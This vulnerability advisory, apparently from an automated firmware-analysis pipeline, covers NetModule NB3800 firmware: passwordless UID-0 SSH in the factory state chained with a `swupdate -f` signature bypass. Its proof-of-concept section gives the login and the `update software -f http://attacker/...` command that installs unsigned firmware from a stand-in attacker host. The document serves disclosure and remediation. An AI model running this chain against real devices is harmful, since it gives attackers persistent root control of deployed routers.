# NetModule (Belden) NB3800 — Factory-default passwordless SSH (UID 0) chained with the `swupdate -f` signature bypass allows unauthenticated installation of unsigned firmware

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-1392 (Use of Default Credentials); chain: CWE-347 (Improper Verification of Cryptographic Signature), CWE-306 (Missing Authentication for Critical Function) |
| CVSS 3.1 | 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | NB3800_Software_Release-signed.img (software 5.0.0.100, build 20260731083109) |
| SHA-256 | 1f70baaae449d42ed9b70ceb6c1dd4bd823968b4b7f6bcc6bfd57f13194c7063 |
| Vendor | NetModule (Belden) |
| Firmware ID | B12-17 |
| Report date | 2026-12-28 |

## Summary

The firmware ships in a factory state in which the SSH server is enabled with blank-password login allowed
(`dropbear -B`), the `admin` and `root` accounts have empty password hashes and UID 0, and the firewall is
disabled. In emulation the vendor's own init script started `dropbear -p 22 -T 10 -B`, and an SSH client was
authenticated with the `none` method — no password is sent at all — as `admin` (UID 0). The update tool
`/usr/bin/swupdate` implements RSA-4096/SHA-512 signature verification against a Belden PKI trust anchor, but its
`-f`/`-F` switch turns the "Image is not signed!" rejection (exit code 10) into "Forcing installation of an
unsigned image." and continues to the install stage without any signature check. The switch is exposed through the
admin CLI (`update software -f <URL>`). Chained, a network attacker who can reach TCP/22 of a device that has not
completed initial setup obtains a UID-0 shell without credentials and can install arbitrary unsigned firmware,
including the SPL and U-Boot images.

Precondition: the device is in its factory-default state (no admin password set yet, or reset to factory defaults).
Devices that completed the initial setup and set an admin password are not affected by the first link of the chain.

## Vulnerability Details

### 1. Factory state: SSH on, blank-password UID-0 accounts, firewall off

`/etc/default/dropbear` (shipped, read-only rootfs) enables the server and blank-password logins:
`DROPBEAR_STATUS=1`, `DROPBEAR_PORT=22`, `DROPBEAR_PWLOGIN=1`, `DROPBEAR_BLANK_PW_LOGIN=1`, `DROPBEAR_ROOTLOGIN=1`.
`/etc/init.d/dropbear:67-69` translates that into the `-B` switch and line 77 starts `dropbear $args`:

![image](image/1.png)

`/etc/shadow:1-2` contains `admin::15069:0:99999:7:::` and `root::15069:0:99999:7:::` (empty password hash), and
`/etc/passwd:1-2` gives both accounts UID 0 (`admin` with shell `/usr/bin/cli-interactive`, `root` with
`/bin/ash`). The factory configuration `etc/config/factory-config.cfg.gz` has `ssh.status=1` (line 13770),
`ssh.pwlogin=1` (13772), `ssh.rootlogin=1` (13773), `admin.password=` (12708), `admin.hash=` (12710) and
`firewall.status=0` (6592). The web CLI makes the same assumption (`home/www-data/cli.php:207-208`: "allow full
access for admin without password in factory state").

![image](image/2.png)

With `-B` and an empty shadow hash, dropbear 2020.81 accepts the SSH `none` authentication method outright; the
client never sends a password (see Emulation Verification).

### 2. `swupdate -f` / `-F`: signature verification is skipped for unsigned images

`/usr/bin/swupdate` (ELF32 ARM EABI5, Thumb, musl, image base 0x10000, banner "version 3.0"; addresses below are
virtual addresses) parses its options with the optstring `d:g:n:pt:ifraFshv` at 0x417a8. The getopt jump table at
0x14bc0 sends both `'F'` and `'f'` to 0x14c85, which sets bit 1 of the global flags byte (`ldrb.w r3,[r4,#0x4c]` at
0x14c84, `orr r3,r3,#2` at 0x14c8e, `strb.w r3,[r4,#0x4c]` at 0x14c92):

![image](image/3.png)

The tag loop (0x39da4) handles the case "no manifest (0x8000) seen yet and the first tag is not a manifest" at
0x3a0ee. It tests the flags bit (`ands r3,r3,#2` at 0x3a100): if clear it logs "Image is not signed!" (0x472f4) and
returns 10; if set it logs "Forcing installation of an unsigned image." (0x472c8) and branches back to 0x39dd0 to
keep processing the image — no digest or signature check is performed for the rest of the run:

![image](image/4.png)

The end-of-package gate (0x3bf40) requires a HEADER CRC tag (0xFFF; a mismatch is only tolerated when the force bit
is set, 0x3aeb4) and a family tag; the forced path (0x3bf6a-0x3bfb4) never calls `finishValidation` (0x16a38) and
goes to install dispatch as soon as a payload is not up to date. The default path is fail-closed: in emulation a
signed image with one flipped payload byte was rejected at `finishValidation` with "image validation against
signature failed (at finish)" / "Package could not be verfified against signature".

The switch is reachable from the admin CLI: `/usr/bin/cli` advertises `[-hfrsnbv] <software|config|firmware
<module>|license|sshkeys> <URL>`, and `usr/local/sbin/www-scripts/maintenance/updateSoftware:112-115` maps `-f` to
`SWUPDATE_ARGS="$SWUPDATE_ARGS -f"` before line 179 runs `download "$URL" "-" "$DLERR" | swupdate $SWUPDATE_ARGS -`.

### 3. Chain

network → TCP/22 (firewall disabled) → SSH `none` authentication as `admin` or `root` (UID 0) → `update software -f
http://attacker/unsigned_update.img` (or `swupdate -f` directly) → unsigned image accepted → payload written to the
inactive root partition (and SPL/U-Boot/LOGIC images if supplied) → persistent root code execution.

## Proof of Concept

`poc/make_unsigned.py` builds a 371-byte unsigned TLV image (FAMILY `NETBOLT`, MODEL
`3701.FFFF`/`3711.FFFF`/`3800.FFFF`, release/build/date/profile/version tags, HEADER CRC, a ROOTFS IMAGE tag
holding an attacker `tar.gz`, end marker; no manifest, no certificates, no signature):

```
python3 -I poc/make_unsigned.py /tmp/unsigned_update.img      # md5 bb3d58eb21a23d02e830b53458f121cf
ssh admin@<device>                                            # no password prompt, no password sent
update software -f http://attacker/unsigned_update.img        # equivalent: swupdate -f -v /tmp/unsigned_update.img
```

Expected on the device: "Forcing installation of an unsigned image." … "root1 will become the new root partition".
Without `-f` the same image is rejected with "Image is not signed!" (exit code 10). Static reproduction of the code
evidence:

```
llvm-objdump -d --triple=thumbv7-linux-musleabihf --start-address=0x14b94 --stop-address=0x14c96 usr/bin/swupdate
llvm-objdump -d --triple=thumbv7-linux-musleabihf --start-address=0x3a0ee --stop-address=0x3a130 usr/bin/swupdate
```

## Emulation Verification

Level 1, full-system QEMU (armhf). The rootfs (ROOTFS tag 0x1000, 2,683 files, 87 MB) was unpacked from the image
and booted with the IotAgentQemu live harness: kernel `~/datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp`, `-M virt,highmem=off -cpu cortex-a15 -m 512`, guest 192.168.0.1, `hostfwd=tcp:127.0.0.1:33721-192.168.0.1:22`. Driver
command (`poc/emu_driver.py`, a wrapper around `FamilyLiveRuntime` that forwards guest port 22):

```
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH; cd ~/IotAgentQemu
~/.conda/envs/iotverify/bin/python <report_dir>/poc/emu_driver.py --rootfs <unpacked_rootfs> \
    --work /tmp/b1217_emu --serve <report_dir>/poc
# guest:  /etc/init.d/dropbear start
# host:   ssh -v -T -p 33721 admin@127.0.0.1 'id'                      (no password supplied)
# host:   ssh -tt -p 33721 root@127.0.0.1 'chroot /tmp/jail /usr/bin/swupdate -f -v /tmp/final.img'
```

Observed (real captured output, excerpt):

![image](image/5_emulation.png)

* The vendor init script starts `dropbear -p 22 -T 10 -B`, listening on `0.0.0.0:22`.
* `ssh -v` reports `Authenticated to 127.0.0.1 ([127.0.0.1]:33721) using "none".` and `id` prints `uid=0(admin)
  gid=0(root) groups=0(root)`.
* Control: the same binary with the same `/etc/shadow`, started without `-B` (`dropbear -p 80 -T 10`), answers
  `Permission denied (publickey,password).` to both an empty and a wrong password.
* `swupdate -v` on the unsigned image: "ERROR: Image is not signed!" / "Exiting with code 10".
* `swupdate -f -v` on the same image: "Will force things" … "Forcing installation of an unsigned image." … "Model
  '3800' matched" … "Stored backup (58 kB)" … "root1 will become the new root partition" … "Erasing second root partition" → "ERROR: Cannot erase new root partition" (exit code 5).

What was not demonstrated: the actual flash write. The emulated guest has no NetModule flash partitions, so the run
stops when swupdate tries to erase the inactive root partition; the signature gate, the model check and the
decision to install the attacker payload were exercised, the MTD write was not.

Emulation accommodations (the vendor binaries were not modified): the harness mounts `/etc` read-only, so host keys
were generated into a tmpfs on `/etc/dropbear` and `/etc/default` got a placeholder `system-info` (the real one is
produced at boot by S030 from the `system-info.ko` module, which cannot be loaded on the 6.1 emulation kernel);
`/var/lock` was created; `/dev` was remounted read-write and `devpts` mounted to obtain a PTY. swupdate was run in
a chroot (`/tmp/jail`, `poc/emu_guest_setup.sh`) whose `/proc` is a plain directory providing a synthetic
`/proc/sysinfo` tree (`nbhw=14` for two root partitions, release `5.0.0.100`, profile/family `NETBOLT`, model
`3800`, `partitions/root0/flags=active`) and the real `/logic/release-info` from the LOGIC payload. The harness
readiness probe reported `BootFail` only because lighttpd could not open `/var/log/lighttpd/error.log`; the web UI
path was therefore not exercised.

## Impact

On a factory-default device reachable on TCP/22, an unauthenticated attacker obtains a UID-0 shell and can install
arbitrary unsigned firmware: full control of the device, persistence across reboots and firmware updates, and —
because the SPL (0x4000) and U-Boot (0x5000) images go through the same updater — the ability to replace the boot
chain. The Belden release-signing PKI is bypassed entirely. A device that was reset to factory defaults
(decommissioned, resold, or after a factory reset) is exposed again.

## Suggested Remediation

1. Do not ship SSH password login enabled with blank passwords: remove `-B` (`DROPBEAR_BLANK_PW_LOGIN`), store
   locked hashes (`!`/`*`) for `admin`/`root` until the initial setup sets a password, and keep SSH disabled until
   then.
2. Remove the `-f`/`-F` force switch from swupdate, or make it refuse unsigned images, so that every update entry
   point enforces signature verification and fails closed.
3. Enable the firewall in the factory configuration and restrict SSH to the management interface; consider
   anti-rollback protection (no downgrade check was found).

## Verification notes

Re-verified against the real image (SHA-256 matches the queue entry): TLV table re-parsed; rootfs unpacked and
`/etc/default/dropbear`, `/etc/init.d/dropbear`, `/etc/shadow`, `/etc/passwd`, `cli.php`, `factory-config.cfg.gz`,
`updateSoftware` and `/usr/bin/cli` read from the extracted files; swupdate optstring, jump table, flag handling,
unsigned branch, HEADER CRC handler and end gate disassembled with `llvm-objdump`; all dynamic results above
captured from the running emulation. No recheck report exists for B12-17. Differences from the batch-12 analysis
report:

* The "allow full access for admin without password in factory state" comment is on `cli.php:208` (the `if` is on
  line 207), not line 207.
* Tag semantics per swupdate's own name table: 0x102 = FAMILY, 0x104 = PROFILE, 0x5 = UBOOT VERSION, 0x7 = LOGIC
  VERSION, 0x4000 = SPL IMAGE, 0x5000 = UBOOT IMAGE. The report called 0x5000 the SPL payload.
* The report's open point ("dynamic confirmation that dropbear -B accepts the empty shadow hash") is now confirmed;
  the mechanism is stronger than "blank password accepted": with `-B` and an empty hash dropbear accepts the `none`
  method, so no password is transmitted.
* A tampered signed image was rejected with exit code 2 ("Invalid Package") at `finishValidation`, not code 11 as
  `updateSoftware:220-221` suggests for signature failures.
* The forced path additionally requires a HEADER CRC tag (0xFFF) and a family tag at the end gate; the report did
  not mention the header flag.
* The HEADER CRC is a zlib-style CRC-32 (function at 0x4036c), but the byte range it covers could not be reproduced
  offline; the PoC uses the value swupdate itself reported ("must be 0xbf1966f8").

## References

- Firmware URL: https://share.netmodule.com/public/system-software/latest/NB3800_Software_Release-signed.img
- Firmware ID: B12-17
- Prior analysis: `analysis_batch_12/runs/B12-17/report.md`, `verdict.json`
- Emulation tooling: `tools/emu/EMULATION_GUIDE.md`, `~/IotAgentQemu/experiments/mvp_guardrailed_harness`
